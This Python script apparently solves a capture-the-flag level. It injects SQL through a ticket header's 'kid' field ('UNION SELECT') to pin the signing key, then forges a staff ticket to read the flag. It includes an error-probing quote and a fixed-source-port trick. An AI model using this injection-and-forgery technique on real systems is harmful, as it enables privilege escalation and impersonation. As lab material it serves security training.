#!/usr/bin/env python3
"""l5 solve — SQL injection through the ticket header's `kid`.

The desk verifies tickets by looking the signing key up by kid:

    SELECT material FROM keys WHERE kid = '<kid>'

The kid comes straight from the (attacker-controlled) token header. Inject a
kid that makes the query return our own key material, then forge a staff
ticket signed with it. VIEW with a staff ticket shows the L5 flag.

usage: l5_forge.py <desk-host> <desk-port> [--sport <port>]

The desk sits behind the l4 filter, which knows a client by its source port:
--sport sends every request from one fixed port, the one warmed on the
diagnostics port.
"""

import argparse
import base64
import hashlib
import hmac
import json
import secrets
import socket
import time

SECRET = b"letmein"  # the key material we pin via SQLi
KID = "x' UNION SELECT 'letmein' --"


def b64u(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


class Desk:
    def __init__(self, host: str, port: int, sport: int = 0):
        self.addr = (host, port)
        self.sock = socket.socket(
            socket.AF_INET6 if ":" in host else socket.AF_INET, socket.SOCK_DGRAM
        )
        if sport:
            self.sock.bind(("", sport))
        self.sock.settimeout(2.0)

    def cmd(self, line: str, tries: int = 6) -> str:
        for _ in range(tries):  # udp is lossy: just ask again
            self.sock.sendto(line.encode(), self.addr)
            answer = self.answer()
            if answer is not None:
                return answer
        raise RuntimeError(f"desk did not answer: {line!r}")

    def answer(self) -> str | None:
        """Text line from the desk, or None on timeout.

        The source port is shared with the l6 client: its binary frames can still
        arrive here, so anything that is not text is skipped.
        """
        while True:
            try:
                data, _ = self.sock.recvfrom(2048)
            except TimeoutError:
                return None
            try:
                return data.decode()
            except UnicodeDecodeError:
                continue


def forge_staff_ticket() -> str:
    now = int(time.time())
    header = {"typ": "ticket", "alg": "HS256", "kid": KID}
    claims = {
        "iss": "l5-desk",
        "sub": "alice",
        "role": "staff",
        "iat": now,
        "exp": now + 3600,
        "jti": secrets.token_hex(4),
    }
    signing = b64u(json.dumps(header).encode()) + "." + b64u(json.dumps(claims).encode())
    sig = hmac.new(SECRET, signing.encode(), hashlib.sha256).digest()
    return signing + "." + b64u(sig)


def forge(desk: Desk, log=None) -> tuple[str, str, str]:
    """Возвращает (сервисный билет, билет посетителя, флаг L5); log — печать строк."""
    say = log or (lambda _line: None)

    say(f"[*] desk says: {desk.cmd('HELP').splitlines()[0]}")

    # 1. open a session and grab a visitor ticket — the honest flow
    auth = desk.cmd("AUTH alice")
    say(f"[*] {auth}")
    sid = auth.split()[-1]
    ticket = desk.cmd(f"TICKET {sid}")[3:]
    say(f"[*] VISITOR: {ticket}")

    # 2. probe: a stray quote in the kid surfaces the SQL error
    hdr = b64u(json.dumps({"typ": "ticket", "alg": "HS256", "kid": "'"}).encode())
    parts = ticket.split(".")
    probe = hdr + "." + parts[1] + "." + parts[2]
    say(f"[*] probe: {desk.cmd(f'VALIDATE {probe}')}")

    # 3. forge: pin the key material via the kid, sign our own staff ticket
    forged = forge_staff_ticket()
    say(f"[+] FORGED: {forged}")
    if "role=staff" not in desk.cmd(f"VALIDATE {forged}"):
        raise RuntimeError("forge failed: the desk did not accept the forged ticket as staff")

    # 4. collect the flag
    view = desk.cmd(f"VIEW {forged}")
    say("[+] VIEW:\n" + "\n".join("    " + line for line in view.splitlines()))
    flag = next(
        line.partition("flag:")[2].strip() for line in view.splitlines() if line.startswith("flag:")
    )
    return forged, ticket, flag


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("host")
    parser.add_argument("port", type=int)
    parser.add_argument(
        "--sport", type=int, default=0, help="fixed UDP source port for every request"
    )
    args = parser.parse_args()
    staff, visitor, flag = forge(Desk(args.host, args.port, args.sport), print)
    print(f"[+] staff: {staff}")
    print(f"[+] visitor: {visitor}")
    print(f"flag: {flag}")


if __name__ == "__main__":
    main()
